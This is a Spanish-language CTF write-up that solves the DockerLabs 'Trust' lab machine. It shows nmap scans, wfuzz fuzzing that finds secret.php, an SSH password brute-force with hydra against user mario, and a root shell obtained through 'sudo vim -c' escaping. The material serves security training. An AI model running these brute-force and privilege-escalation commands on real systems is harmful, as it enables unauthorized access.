---
title: Trust DockerLabs WriteUp
published: true
---

El dia de hoy estaremos resolviendo la maquina `Trust` de la plataforma de `DockerLabs`

Iniciaremos como siempre haciendo un escaneo con nmap

```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2 -oG allPorts

PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: 9E:45:99:94:81:F6 (Unknown)

```
Ahora haremos un escaneo de los servicios que corren en esos puertos

```bash
nmap -sCV -p22,80 172.17.0.2 -oN targeted

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
| ssh-hostkey: 
|   256 5e:b9:df:0a:50:2a:f0:91:1a:eb:98:0b:48:48:65:7a (ECDSA)
|_  256 25:57:77:23:b1:fc:32:bf:af:02:f6:1e:50:ad:0c:8c (ED25519)
80/tcp open  http    PHP cli server 5.5 or later
|_http-title: Apache2 Debian Default Page: It works

```

Bien, al buscar alguna vulnerabilidad para ssh no encontramos nada

```bash
searchsploit OpenSSH 9.2p1

Exploits: No Results
Shellcodes: No Results

```

Procedemos a ver de manera visual la parte web donde no encontramos gran cosa mas que la pagina defaultde apache 

![captura](/assets/Trust/cap1.png)

Empezamos con la busqueda de algun directorio pero wfuzz no encuentra nada por lo que se procede a hacer nuevamente fuzzing pero usando extensiones de ficheros 

```bash
cat ext.txt

php
html
txt

```
Se añade el diccionario de extensiones a nuestro wfuzz con la opcion `-w` para añadir un diccionario mas y `FUZ2Z` para indicarle donde tiene que ir ese segundo diccionario

```bash
wfuzz -c --hc=404 -t 500 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -w ext.txt http://trust.dl/FUZZ.FUZ2Z

********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://trust.dl/FUZZ.FUZ2Z
Total requests: 882184

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000002:   200        368 L    933 W      10701 Ch    "index - html"
000020561:   200        39 L     78 W       926 Ch      "secret - php"

```

Se encuentra un fichero llamado `secret.php` donde podemos ver lo siguiente

![captura](/assets/Trust/cap2.png)

Un texto donde claramente dice que la web `no se puede hackear` y entonces tenemos que hacer caso, si no se puede pues no se puede y lo unico que podemos hacer es apagar la maquina e irnos a descansar y hasta aca quedaria la resolucion y en un principio nos podriamos ir a dormir

<p align="center">
  <img src="/assets/Trust/image.jpeg" alt="Descripción de la imagen" width="400">
</p>


jsjsj, siguiendo con la resolucion por la parte web no vamos a encontrar nada mas, pero tenemos un usuario que se llama `Mario` podriamos intentar hacer fuerza bruta con hydra por ssh y ver si podemos obtener la contraseña en caso de que sea muy debil

```bash
hydra -t 5 -l mario -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2:22

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-30 14:34:14
[DATA] max 5 tasks per 1 server, overall 5 tasks, 14344399 login tries (l:1/p:14344399), ~2868880 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: `mario`   password: `chocolate`

```

y obtenemos una contraseña valida `mario:chocolate` probemos ssh

```bash
sshpass -p "chocolate" ssh mario@172.17.0.2
Linux 351841346a2d 7.2.15+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 7.2.15-1kali1 (2026-11-03) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Wed Dec 30 19:58:03 2026 from 172.17.0.1
mario@351841346a2d:~$ 

```
Las credenciales son validas, al enumerar el sistema y hacer un `sudo -l` vemos que tenemos permiso de ejecutar `vim` como cualquier usuario

```bash
mario@351841346a2d:~$ sudo -l
[sudo] password for mario:
Matching Defaults entries for mario on 351841346a2d:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User mario may run the following commands on 351841346a2d:
    (ALL) /usr/bin/vim
mario@351841346a2d:~$

```
Con `vim` hay una forma de escapar comandos y ya que podemos usar vim como el usuario `root` podriamos escapar un comando para que nos de una shell, esta informacion se puede consultar desde `GTFOBins`

```bash
mario@351841346a2d:~$ sudo vim -c ':!/bin/bash'

root@351841346a2d:/home/mario# whoami
root
root@351841346a2d:/home/mario# id
uid=0(root) gid=0(root) groups=0(root)
root@351841346a2d:/home/mario#

```

Y ya quedo, una maquina bastante easy peasy que lo resuelve hasta tu abuela en bici



